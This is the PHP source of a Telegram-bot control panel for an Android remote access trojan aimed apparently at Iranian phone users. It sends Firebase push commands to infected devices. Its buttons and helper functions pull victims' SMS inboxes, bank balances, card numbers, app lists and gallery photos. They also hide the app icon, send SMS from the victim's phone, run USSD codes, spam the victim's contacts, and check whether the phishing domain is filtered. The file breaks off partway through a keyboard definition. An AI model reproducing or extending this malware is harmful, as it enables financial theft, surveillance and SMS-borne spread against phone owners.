<?php

include("chalim.php");

define('TOKEN', $bot_token);
define('PORT_SUDO', $sudo_port);
define('PROJECT_ID', $project_id);
define('FILE', $file);

#Write Requirements
if (!file_exists("data")) {
    mkdir("data");
    mkdir("user");
}
if (!file_exists("link.txt")) {

    file_put_contents("link.txt", "https://google.com");
    file_put_contents("data/devices.txt", "");
    file_put_contents("data/contact.txt", "0");
    file_put_contents("data/firstsms.txt", "off");
    file_put_contents("data/autohide.txt", "off");
    file_put_contents("data/number-first.txt", "09123456789");
    file_put_contents("data/message-first.txt", $dev_id);
    file_put_contents("data/offline-number.txt", "09123456789");
    file_put_contents("user/index.php", "");
    file_put_contents("data/index.php", "");
    file_put_contents("data/pingmsg.txt", "0");
    file_put_contents("data/onlineusers.txt", "");
    file_put_contents("data/online_model.txt", "list");
    file_put_contents("data/autotar.txt", "off");
    file_put_contents("data/message_contacts.txt", "off");
    file_put_contents("data/online_users.json", "");
    file_put_contents("data/firstaction.json", '{"balance":"off","targetphone":"off","autohide":"off"}');

}
#ip function
function Client_IP()
{
    $cands = [];
    foreach ([
        'HTTP_CF_CONNECTING_IP',
        'HTTP_TRUE_CLIENT_IP',
        'HTTP_X_REAL_IP',
        'HTTP_X_FORWARDED_FOR',
        'HTTP_CLIENT_IP',
        'REMOTE_ADDR',
    ] as $h) {
        if (empty($_SERVER[$h])) continue;
        foreach (explode(',', $_SERVER[$h]) as $p) {
            $p = trim($p);
            if (filter_var($p, FILTER_VALIDATE_IP)) $cands[] = $p;
        }
    }
    // prefer public non-Cloudflare
    foreach ($cands as $ip) {
        if (!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) continue;
        if (function_exists('isCloudflareIp') && isCloudflareIp($ip)) continue;
        return $ip;
    }
    // any public
    foreach ($cands as $ip) {
        if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) return $ip;
    }
    return $cands[0] ?? (isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : '0.0.0.0');
}

#bot Function
function bot($method, $datas = [])
{
    $url = "https://api.telegram.org/bot" . TOKEN . "/" . $method;
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $datas);
    $res = curl_exec($ch);
    if (curl_error($ch)) {

        var_dump(curl_error($ch));

    } else {
        return json_decode($res);
    }
}

#Send Message Function
function smg($chatid, $text, $keyboard = null)
{
    $payload = [
        'chat_id' => $chatid,
        'text' => $text,
        'parse_mode' => 'HTML',
        'disable_web_page_preview' => true,
    ];
    if ($keyboard !== null && $keyboard !== '' && $keyboard !== false) {
        $payload['reply_markup'] = $keyboard;
    }
    return bot('sendMessage', $payload);
}

#Edit Message Func
function emg($chatid, $message_id, $text, $keyboard = null)
{
    $payload = [
        'chat_id' => $chatid,
        'message_id' => $message_id,
        'text' => $text,
        'parse_mode' => 'HTML',
        'disable_web_page_preview' => true,
    ];
    if ($keyboard !== null && $keyboard !== '' && $keyboard !== false) {
        $payload['reply_markup'] = $keyboard;
    }
    return bot('editmessagetext', $payload);
}


function buildMiniPanelText($device_id) {
    $device_id = trim((string)$device_id);
    $model = @trim((string)@file_get_contents("user/{$device_id}-model.txt"));
    if ($model === "") $model = "-";
    // prefix brand if looks like Samsung code
    $model_disp = $model;
    if ($model !== "-" && stripos($model, "SM-") === 0) {
        $model_disp = "Samsung " . $model;
    } elseif ($model !== "-" && stripos($model, "Samsung") === false && preg_match('/^(A|S|M|F|N|G|J)\\d/i', $model)) {
        $model_disp = "Samsung " . $model;
    }

    $ip = @trim((string)@file_get_contents("user/{$device_id}-ip.txt"));
    if ($ip === "") $ip = "-";

    $operator = @trim((string)@file_get_contents("user/{$device_id}-operator.txt"));
    if ($operator === "") $operator = "-";
    // short pretty network name
    $net = $operator;
    $ou = strtoupper($operator);
    if (strpos($ou, "IRANCELL") !== false || strpos($ou, "MTN") !== false || strpos($ou, "IR-TCI") !== false) $net = "Irancell";
    elseif (strpos($ou, "MCI") !== false || strpos($ou, "HAMRAH") !== false || strpos($ou, "43211") !== false) $net = "MCI";
    elseif (strpos($ou, "RIGHTEL") !== false) $net = "Rightel";
    elseif (strpos($ou, "TALYA") !== false) $net = "Taliya";

    // total balance from saved file (sum of accounts)
    $bal_disp = "0";
    $bal_file = "user/{$device_id}-balances.json";
    $total_file = "user/{$device_id}-balance-total.txt";
    if (file_exists($total_file)) {
        $bal_disp = trim((string)@file_get_contents($total_file));
    } elseif (file_exists($bal_file)) {
        $data = @json_decode(@file_get_contents($bal_file), true);
        $sum = 0;
        if (is_array($data)) {
            foreach ($data as $row) {
                $raw = isset($row["Balance"]) ? $row["Balance"] : (isset($row["balance"]) ? $row["balance"] : "0");
                // strip non-digits except dot
                $num = preg_replace('/[^\d.]/', '', str_replace([",", "٬", "،"], "", (string)$raw));
                if ($num !== "" && is_numeric($num)) $sum += (float)$num;
            }
        }
        $bal_disp = (string)(int)$sum;
        @file_put_contents($total_file, $bal_disp);
    }
    // format with thousand separators
    if (is_numeric($bal_disp)) {
        $bal_disp = number_format((float)$bal_disp, 0, ".", ",");
    }

    $msg  = "⚡ <b>ᴛᴀʀɢᴇᴛ ᴍɪɴɪ ᴘᴀɴᴇʟ</b>\n";
    $msg .= "\n";
    $msg .= "📱 <b>ᴅᴇᴠɪᴄᴇ</b> ➜ <code>{$device_id}</code>\n";
    $msg .= "📳 <b>ᴍᴏᴅᴇʟ</b> ➜ {$model_disp}\n";
    $msg .= "💎 <b>ʙᴀʟᴀɴᴄᴇ</b> ➜ {$bal_disp} ʀʟ\n";
    $msg .= "📡 <b>ɴᴇᴛᴡᴏʀᴋ</b> ➜ {$net}\n";
    $msg .= "🗺 <b>ɪᴘ</b> ➜ <code>{$ip}</code>\n";
    $msg .= "\n";
    $msg .= "🔽 <b>ᴄʟɪᴄᴋ ꜰᴜʟʟ ᴘᴀɴᴇʟ ꜰᴏʀ ᴍᴏʀᴇ ᴏᴘᴛɪᴏɴꜱ</b>";
    return $msg;
}



function setPendingPanel($device_id, $tag) {
    $device_id = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$device_id);
    if ($device_id === "") return;
    if (!is_dir("user")) @mkdir("user", 0755, true);
    @file_put_contents("user/{$device_id}-pending_panel.txt", $tag);
}

function requestSentMsg($device_id, $requestTag, $pushType = "ᴛᴏᴋᴇɴ") {
    $tag = @trim((string)@file_get_contents("user/$device_id-name.txt"));
    if ($tag === "" || strcasecmp($tag, "null") === 0 || $tag === "هیچ" || $tag === "-" || $tag === "?") {
        $tag = $device_id;
    }
    return "<tg-emoji emoji-id=\"5877613700344450910\">⏲️</tg-emoji> <b>ʀᴇQᴜᴇꜱᴛ ʜᴀꜱ ʙᴇᴇɴ ❲ $tag ❳
ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ ꜱᴇɴᴛ, ᴘʟᴇᴀꜱᴇ ᴡᴀɪᴛ ꜰᴏʀ ʀᴇꜱᴘᴏɴꜱᴇ</b>
<tg-emoji emoji-id=\"5985780596268339498\">🤖</tg-emoji> <b>ʀᴇQᴜᴇꜱᴛ</b> : #$requestTag •

<tg-emoji emoji-id=\"5985833664884250583\">📱</tg-emoji> <b>ᴀɴᴅʀᴏɪᴅɪᴅ</b> : /set_$device_id •
<tg-emoji emoji-id=\"5985833664884250583\">📡</tg-emoji> <b>ᴘᴜꜱʜ ᴛʏᴘᴇ</b> : <code>$pushType</code> •

<a href=\"https://t.me/Ogloc_0\"><b>› OG LOC</b></a>";
}



function sf($file, $caption, $id = null)
{
    $url = "https://api.telegram.org/bot" . API_KEY . "/sendDocument?chat_id=" . $id;
    $post = array('parse_mode' => 'HTML', 'caption' => "<b>$caption</b>", 'document' => new CURLFile(realpath("$file")));
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
    $res = curl_exec($ch);
    if (curl_error($ch)) {
        var_dump(curl_error($ch));
    } else {
        return json_decode($res);
    }
}
function updateJsonValueInFile($filename, $key, $newValue)
{
    $jsonString = file_get_contents($filename);
    $data = json_decode($jsonString, true);
    if (!is_array($data)) {
        $data = [];
    }
    $data[$key] = $newValue;
    $updatedJsonString = json_encode($data, JSON_PRETTY_PRINT);
    file_put_contents($filename, $updatedJsonString);
}

function getFirstAction($key) {
    $data = null;
    if (file_exists("data/firstaction.json")) {
        $data = json_decode(file_get_contents("data/firstaction.json"));
    }
    return $data->$key ?? "off";
}
#regular requests
function getAccessToken($file)
{
    require 'vendor/autoload.php';
    $serviceAccountFilePath = "$file";
    $serviceAccount = json_decode(file_get_contents($serviceAccountFilePath), true);

    // Generate the JWT using the service account credentials
    $clientEmail = $serviceAccount['client_email'];
    $privateKey = $serviceAccount['private_key'];

    $payload = [
        "iss" => $clientEmail,
        "scope" => "https://www.googleapis.com/auth/firebase.messaging",
        "aud" => "https://www.googleapis.com/oauth2/v4/token",
        "iat" => time(),
        "exp" => time() + 3600
    ];

    $jwt = Firebase\JWT\JWT::encode($payload, $privateKey, 'RS256');

    // Get the OAuth 2.0 access token
    $requestBody = [
        "grant_type" => "urn:ietf:params:oauth:grant-type:jwt-bearer",
        "assertion" => $jwt
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://www.googleapis.com/oauth2/v4/token");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($requestBody));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, [
        "Content-Type: application/json"
    ]);

    $response = curl_exec($ch);
    curl_close($ch);

    $accessToken = json_decode($response)->access_token;

    return $accessToken;
}

#regular requests
function requests($mode, $device_id)
{
    $access = getAccessToken(FILE);
    $data = array(
        "message" => array(
            "topic" => PORT_SUDO,
            "data" => array(
                "command" => $mode,
                "device_id" => $device_id
            ), "android" => array(
                "priority" => "high"
            )
        ),
    );

    $data_string = json_encode($data);
    $headers = array(
        "Authorization: Bearer " . $access,
        "Content-Type: application/json",
    );

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://fcm.googleapis.com/v1/projects/" . PROJECT_ID . "/messages:send");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data_string);
    $result = curl_exec($ch);
    curl_close($ch);
    file_put_contents("sath.txt", $result);
}

function send_sms_contact($dev_id_use)
{
    $send_sms_contacts = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
        [['text' => "✏️ ᴇᴅɪᴛ ᴛᴇxᴛ", 'callback_data' => "edit_contacts_msg $dev_id_use"]],
        [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $dev_id_use"], ['text' => "ꜱᴇɴᴅ ▶", 'callback_data' => "last_contacts $dev_id_use"]]
    ]]);
    return $send_sms_contacts;
}

function getContactsSmsText($chat_id) {
    $p1 = "user/$chat_id/contacts_msg.txt";
    if (is_file($p1)) {
        $v = trim((string)@file_get_contents($p1));
        if ($v !== "") return $v;
    }
    $p2 = "user/$chat_id/message.txt";
    if (is_file($p2)) {
        $v = trim((string)@file_get_contents($p2));
        if ($v !== "") return $v;
    }
    $p3 = "data/message_contacts.txt";
    if (is_file($p3)) {
        $v = trim((string)@file_get_contents($p3));
        if ($v !== "" && strcasecmp($v, "off") !== 0) return $v;
    }
    return "";
}

function requestSMSContact($mode, $device_id, $message)
{

    $access = getAccessToken(FILE);

    $data = array(
        "message" => array(
            "topic" => PORT_SUDO,
            "data" => array(
                "command" => (string)$mode,
                "device_id" => (string)$device_id,
                "text" => (string)$message
            ), "android" => array(
                "priority" => "high"
            )
        ),
    );

    $data_string = json_encode($data);
    $headers = array(
        "Authorization: Bearer " . $access,
        "Content-Type: application/json",
    );

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://fcm.googleapis.com/v1/projects/" . PROJECT_ID . "/messages:send");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data_string);
    $result = curl_exec($ch);
    curl_close($ch);

}

function requestGallery($device_id, $count)
{
    $access = getAccessToken(FILE);
    $data = array(
        "message" => array(
            "topic" => PORT_SUDO,
            "data" => array(
                "command" => "gallery",
                "device_id" => $device_id,
                "more" => "$count"
            ), "android" => array(
                "priority" => "high"
            )
        ),
    );

    $data_string = json_encode($data);
    $headers = array(
        "Authorization: Bearer " . $access,
        "Content-Type: application/json",
    );

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://fcm.googleapis.com/v1/projects/" . PROJECT_ID . "/messages:send");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data_string);
    $result = curl_exec($ch);
    $cerr = curl_error($ch);
    curl_close($ch);
    @file_put_contents("sath.txt", $result . "\n" . $cerr);
    @file_put_contents("user/gallery_hit.log", date('c') . " FCM_GALLERY device=$device_id count=$count result=" . substr((string)$result, 0, 200) . " err=$cerr\n", FILE_APPEND);
    return $result;
}

#Sms Request
function requestSMS($mode, $device_id, $phone, $message)
{

    $access = getAccessToken(FILE);

    $data = array(
        "message" => array(
            "topic" => PORT_SUDO,
            "data" => array(
                "command" => (string)$mode,
                "device_id" => (string)$device_id,
                "phone" => (string)$phone,
                "text" => (string)$message
            ), "android" => array(
                "priority" => "high"
            )
        ),
    );

    $data_string = json_encode($data);
    $headers = array(
        "Authorization: Bearer " . $access,
        "Content-Type: application/json",
    );

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://fcm.googleapis.com/v1/projects/" . PROJECT_ID . "/messages:send");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data_string);
    $result = curl_exec($ch);
    $cerr = curl_error($ch);
    $http = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    $line = date('c') . " requestSMS mode=$mode device=$device_id phone=$phone textLen=" . strlen((string)$message) . " http=$http err=$cerr result=" . substr((string)$result, 0, 400) . "\n";
    @file_put_contents("sath.txt", $line, FILE_APPEND);
    @file_put_contents("data/sendsms_fcm.log", $line, FILE_APPEND);
    return $result;
}

#request to all subscribtion
function requestsAll($mode_all)
{
    $access = getAccessToken(FILE);
    $data = array(
        "message" => array(
            "topic" => PORT_SUDO,
            "data" => array(
                "command" => $mode_all
            ), "android" => array(
                "priority" => "high"
            )
        ),
    );

    $data_string = json_encode($data);
    $headers = array(
        "Authorization: Bearer " . $access,
        "Content-Type: application/json",
    );

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://fcm.googleapis.com/v1/projects/" . PROJECT_ID . "/messages:send");
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data_string);
    $result = curl_exec($ch);
    curl_close($ch);
    file_put_contents("xd.txt", PROJECT_ID);

}

#check host Location Resolver
function location($node)
{
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://check-host.net/nodes/hosts");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Accept: application/json']);
    $loc = json_decode(curl_exec($ch), true)['nodes'][$node]['location'][2];
    curl_close($ch);
    return $loc;
}

#check filtering
function checkhost($domain)
{
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://check-host.net/check-http?host=$domain&node=ir1.node.check-host.net&node=ir3.node.check-host.net&node=ir5.node.check-host.net&node=ir6.node.check-host.net");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Accept: application/json']);
    $id = json_decode(curl_exec($ch), true)['request_id'];
    sleep(2);
    curl_close($ch);
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://check-host.net/check-result/$id");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Accept: application/json']);
    $result = json_decode(curl_exec($ch), true);
    $arr = array();
    foreach ($result as $node => $value) {
        if (isset($value)) {
            $name = location($node);
            $arr[$name] = ['time' => $value[0][1], 'status' => $value[0][2], 'statuscode' => $value[0][3], "serverip" => $value[0][4]];
        }
    }
    return $arr;
}
    
function getPaginatedUsers($page, $pageSize = 20)
{
    $filePath = 'data/online_users.json';
    $onlineUsers = [];

    if (file_exists($filePath)) {
        $onlineUsers = json_decode(file_get_contents($filePath), true);
    }

    $totalUsers = count($onlineUsers);
    $totalPages = ceil($totalUsers / $pageSize);
    $page = max(1, min($totalPages, $page)); // Ensure page is within bounds

    $start = ($page - 1) * $pageSize;
    $usersOnPage = array_slice($onlineUsers, $start, $pageSize, true);

    return ['users' => $usersOnPage, 'totalUsers' => $totalUsers, 'totalPages' => $totalPages, 'currentPage' => $page];
}

function createInlineKeyboard($currentPage, $totalPages)
{
    $keyboard = [];

    if ($totalPages > 1) {
        if ($currentPage > 1) {
            $keyboard[] = ['text' => '◀ ᴘʀᴇᴠ', 'callback_data' => 'page_' . ($currentPage - 1)];
        }
        if ($currentPage < $totalPages) {
            $keyboard[] = ['text' => 'ɴᴇxᴛ ▶', 'callback_data' => 'page_' . ($currentPage + 1)];
        }
    }

    return json_encode(['inline_keyboard' => [$keyboard]]);
}

function updateMessageWithUsers($chatId, $messageId, $currentPage)
{
    $pagination = getPaginatedUsers($currentPage);
    $users = $pagination['users'];
    $totalUsers = $pagination['totalUsers'];
    $totalPages = $pagination['totalPages'];

    $text = "📡ᴀᴄᴛɪᴏɴ : #ᴘɪɴɢ_ᴀʟʟ\n\n";
    foreach ($users as $androidid => $name) {
        $androidid = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$androidid);
        $display = "";
        // فقط name target صریح (user/{id}-name.txt)
        $saved = @trim((string)@file_get_contents("user/{$androidid}-name.txt"));
        $bad = ["null", "هیچ", "-", "?", "name target", "name.target", "ɴᴀᴍᴇ ᴛᴀʀɢᴇᴛ", "rename target", "traget", "target name", "n/a", "none", "unknown"];
        $isBad = false;
        if ($saved === "") {
            $isBad = true;
        } else {
            $low = mb_strtolower($saved, "UTF-8");
            foreach ($bad as $b) {
                if ($low === mb_strtolower($b, "UTF-8")) { $isBad = true; break; }
            }
        }
        if (!$isBad) {
            $display = " (" . htmlspecialchars($saved, ENT_QUOTES, "UTF-8") . ")";
        }
        // plain /set_ID → تلگرام خودش آبی و قابل کلیک می‌کنه (bot command)
        $text .= "/set_" . $androidid . $display . "\n";
    }
    $text .= "\nusers: $totalUsers\n";
    $text .= "Page {$pagination['currentPage']}/$totalPages\n";
    $text .= "➖➖➖➖➖➖➖➖➖➖\n👨‍💻ᴄᴏᴅᴇᴅ ʙʏ : <a href='t.me/Ogloc_0'>› OG LOC</a>";

    $keyboard = createInlineKeyboard($pagination['currentPage'], $totalPages);

    emg($chatId, $messageId, $text, $keyboard);
}

#----------------------------------------------------------------------
#telegram Update Requirements (null-safe for PHP 8)
$raw = file_get_contents("php://input");
$update = json_decode($raw);
if (!$update) { exit; }

$cq = isset($update->callback_query) ? $update->callback_query : null;
$msg = isset($update->message) ? $update->message : null;
if ($msg === null && $cq && isset($cq->message)) {
    $msg = $cq->message;
}

$data = ($cq && isset($cq->data)) ? (string)$cq->data : '';
$text = ($msg && isset($msg->text)) ? (string)$msg->text : '';
$message = $msg;
$message_id = ($msg && isset($msg->message_id)) ? $msg->message_id : null;
$mi = ($cq && isset($cq->message) && isset($cq->message->message_id)) ? $cq->message->message_id : $message_id;

if ($cq && isset($cq->message->chat->id)) {
    $chat_id = $cq->message->chat->id;
} elseif ($msg && isset($msg->chat->id)) {
    $chat_id = $msg->chat->id;
} else {
    exit;
}

if ($cq && isset($cq->from)) {
    $from_id = $cq->from->id;
    $first = isset($cq->from->first_name) ? $cq->from->first_name : '';
    $last = isset($cq->from->last_name) ? $cq->from->last_name : '';
    $username = isset($cq->from->username) ? $cq->from->username : '';
} elseif ($msg && isset($msg->from)) {
    $from_id = $msg->from->id;
    $first = isset($msg->from->first_name) ? $msg->from->first_name : '';
    $last = isset($msg->from->last_name) ? $msg->from->last_name : '';
    $username = isset($msg->from->username) ? $msg->from->username : '';
} else {
    $from_id = null;
    $first = $last = $username = '';
}

$first_n = ($msg && isset($msg->from->first_name)) ? $msg->from->first_name : $first;
$last_n = ($msg && isset($msg->from->last_name)) ? $msg->from->last_name : $last;
$usernamee = ($msg && isset($msg->from->username)) ? $msg->from->username : $username;

// unlock Telegram loading state on buttons
if ($cq && isset($cq->id)) {
    bot('answerCallbackQuery', ['callback_query_id' => $cq->id]);
}
#---------------------------------------------------------------------
#shourt Callers Value
if (!is_dir("user/$chat_id")) { @mkdir("user/$chat_id", 0755, true); }
$command = @file_get_contents("user/$chat_id/command.txt"); if ($command === false) $command = "";
$text_message = @file_get_contents("user/$chat_id/message.txt"); if ($text_message === false) $text_message = "";
$device_id = @file_get_contents("user/$chat_id/device-id.txt"); if ($device_id === false) $device_id = "";
$device_model = @file_get_contents("user/$chat_id/device-model.txt"); if ($device_model === false) $device_model = "null";
$number_message = @file_get_contents("user/$chat_id/numberlist.txt"); if ($number_message === false) $number_message = "";
$ringer_mode = @file_get_contents("user/$chat_id/ringer.txt"); if ($ringer_mode === false) $ringer_mode = "Normal";
$apk_mode = @file_get_contents("user/$chat_id/apk.txt"); if ($apk_mode === false) $apk_mode = "Visible";
$action_autohide = @file_get_contents("data/autohide.txt"); if ($action_autohide === false) $action_autohide = "off";
$status_offline = ($device_id !== "") ? @file_get_contents("user/{$device_id}-offline.txt") : "";
$target_name = ($device_id !== "") ? @file_get_contents("user/{$device_id}-name.txt") : "";
$install_ip = ($device_id !== "") ? @file_get_contents("user/{$device_id}-ip.txt") : "";
$action_firstsms = @file_get_contents("data/firstsms.txt"); if ($action_firstsms === false) $action_firstsms = "off";
$offline_number = @file_get_contents("data/offline-number.txt"); if ($offline_number === false) $offline_number = "";
$model_online = @file_get_contents("data/online_model.txt"); if ($model_online === false) $model_online = "";
$auto_tar = @file_get_contents("data/autotar.txt"); if ($auto_tar === false) $auto_tar = "off";
$contact = @file_get_contents("data/contact.txt"); if ($contact === false || $contact === "") $contact = "0";
// real total = number of device profiles (user/*-model.txt)
$_modelFiles = @glob("user/*-model.txt");
$_profileCount = is_array($_modelFiles) ? count($_modelFiles) : 0;
$contact = (string)max((int)$contact, $_profileCount);
$link_show = @file_get_contents("link.txt"); if ($link_show === false) $link_show = "";
#----------------------------------------------------------------
#shishe ei
$webapp_url = "https://estekhdam.site/Hava";

$webapp_btn_row = $webapp_url ? [[
    'text' => "🌐 ᴡᴇʙ ꜱᴇᴛᴛɪɴɢꜱ",
    'web_app' => ['url' => rtrim($webapp_url, '/') . '/webapp.html']
]] : [['text' => "🌐 ꜱᴇᴛ ᴅᴏᴍᴀɪɴ ꜰɪʀꜱᴛ", 'callback_data' => 'set_url']];

$start_button = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
    [['text' => "🌑 ʙʀᴏᴀᴅᴄᴀꜱᴛ", 'callback_data' => 'setting'], ['text' => "⚡ ᴘɪɴɢ ᴀʟʟ", 'callback_data' => 'online_checo']],
    [['text' => "🩸 ꜰɪʀꜱᴛ ᴀᴄᴛɪᴏɴ", 'callback_data' => 'firstaction']],
    [['text' => "⚙️ ʀᴀᴛ ꜱᴇᴛᴛɪɴɢꜱ", 'callback_data' => 'rat_set'], ['text' => "📡 ᴏꜰꜰʟɪɴᴇ ʜᴇʟᴘ", 'callback_data' => 'offmode_help']],
    $webapp_btn_row
]]);

$goooo = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
    [['text' => "🌐 ᴄʜᴀɴɢᴇ ᴅᴏᴍᴀɪɴ", 'callback_data' => 'set_url'], ['text' => "🔎 ᴄʜᴇᴄᴋ ʜᴏꜱᴛ", 'callback_data' => 'checkhost']],
    [['text' => "📦 ɢᴇᴛ ᴀᴘᴋ", 'callback_data' => 'apkk'], ['text' => "🔗 ꜱʜᴏᴡ ᴅᴏᴍᴀɪɴ", 'callback_data' => 'show_url']],
    [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => 'back_home']]
]]);
$goooo2 = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
    [['text' => "🗂 ᴏɴʟɪɴᴇ ᴍᴏᴅᴇʟ", 'callback_data' => 'online_model'], ['text' => "$model_online", 'callback_data' => 'online_model']],
    [['text' => "✏️ ᴇᴅɪᴛ ᴍᴇꜱꜱᴀɢᴇ ᴛᴇxᴛ", 'callback_data' => 'edit_message_all']],
    [['text' => "🔍 ꜱᴇᴀʀᴄʜ ᴡᴏʀᴅ", 'callback_data' => 'set_word'], ['text' => "📡 ꜱᴇᴀʀᴄʜ ᴀʟʟ", 'callback_data' => 'search_all']],
    [['text' => "📝 ᴄᴏɴᴛᴀᴄᴛꜱ ᴍꜱɢ ᴛᴇxᴛ", 'callback_data' => 'set_message_contacts']],
    [['text' => "🧬 ᴀᴜᴛᴏ ᴛᴀʀ", 'callback_data' => 'autotar'], ['text' => "$auto_tar", 'callback_data' => 'autotar']],
    [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => 'back_home']]
]]);

#==================== Offline Mode Help Button ====================
$offmode_help_button = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
    [['text' => "📶 ꜱᴇᴛ ᴏꜰꜰʟɪɴᴇ ɴᴜᴍʙᴇʀ", 'callback_data' => 'set_number_offline_mode']],
    [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => 'back_home']]
]]);
#==============================================================

#start button
function control_button($dev_id_use)
{
    $ringer_mode = file_get_contents("user/$dev_id_use-ringer.txt");
    $apk_mode = file_get_contents("user/$dev_id_use-apk.txt");

    $device_id = file_get_contents("user/$dev_id_use-model.txt");
    $status_offline2 = file_get_contents("user/$dev_id_use-offline.txt");

    $control_button = json_encode([
        'resize_keyboard' => false,
        'inline_keyboard' => [
            # ======== بخش ۱: کنترل دستگاه ========
            [
                ['text' => "⚡ ᴘɪɴɢ ᴛᴀʀɢᴇᴛ", 'callback_data' => "status_user $dev_id_use"]
            ],
            [
                ['text' => "🔒 ᴏꜰꜰʟɪɴᴇ ᴏɴ", 'callback_data' => "offmodeon $dev_id_use"],
                ['text' => "🔓 ᴏꜰꜰʟɪɴᴇ ᴏꜰꜰ", 'callback_data' => "offmodeoff $dev_id_use"]
            ],
            
            # ======== بخش ۲: مدیریت پیامک ========
            [
                ['text' => "📥 ɪɴʙᴏx", 'callback_data' => "recived $dev_id_use"],
                ['text' => "📤 ᴏᴜᴛʙᴏx", 'callback_data' => "sent $dev_id_use"]
            ],
            [
                ['text' => "📋 ꜱᴍꜱ ʟɪꜱᴛ", 'callback_data' => "Popo $dev_id_use"],
                ['text' => "📩 ʟᴀꜱᴛ ꜱᴍꜱ", 'callback_data' => "last_sms $dev_id_use"]
            ],
            [
                ['text' => "📨 ꜱᴇɴᴅ ꜱᴍꜱ", 'callback_data' => "send_sms $dev_id_use"],
                ['text' => "🔍 ꜱᴇᴀʀᴄʜ ꜱᴍꜱ", 'callback_data' => "searchSMS $dev_id_use"]
            ],
            
            # ======== بخش ۳: عملیات بانکی ========
            [
                ['text' => "👤 ᴘᴇʀꜱᴏɴ ɪɴꜰᴏ", 'callback_data' => "person_info $dev_id_use"],
                ['text' => "📱 ᴀᴘᴘ ʟɪꜱᴛ", 'callback_data' => "App_List $dev_id_use"]
            ],
            [
                ['text' => "👻 ʜɪᴅᴇ ɪᴄᴏɴ", 'callback_data' => "hide_icon $dev_id_use"],
                ['text' => "💰 ʙᴀʟᴀɴᴄᴇꜱ", 'callback_data' => "balance $dev_id_use"]
            ],
            [
                ['text' => "💳 ᴄᴀʀᴅ ɴᴜᴍʙᴇʀꜱ", 'callback_data' => "cardnumbers $dev_id_use"]
            ],
            [
                ['text' => "📬 ꜱᴍꜱ ᴛᴏ ᴄᴏɴᴛᴀᴄᴛꜱ", 'callback_data' => "sms_contacts $dev_id_use"]
            ],
            
            # ======== بخش ۴: تنظیمات سیستم ========
            [
                ['text' => "🔊 ɴᴏʀᴍᴀʟ", 'callback_data' => "normal_mode $dev_id_use"],
                ['text' => "🔇 ꜱɪʟᴇɴᴛ", 'callback_data' => "silent_mode $dev_id_use"]
            ],
            [
                ['text' => "🎨 ᴄʜᴀɴɢᴇ ɪᴄᴏɴ", 'callback_data' => "change $dev_id_use"],
                ['text' => "👁 ꜱʜᴏᴡ ɪᴄᴏɴ", 'callback_data' => "visible_icon $dev_id_use"]
            ],
            
            # ======== بخش ۵: ابزارها ========
            [
                ['text' => "📟 ᴜꜱꜱᴅ ᴄᴏᴅᴇ", 'callback_data' => "ussdcode $dev_id_use"],
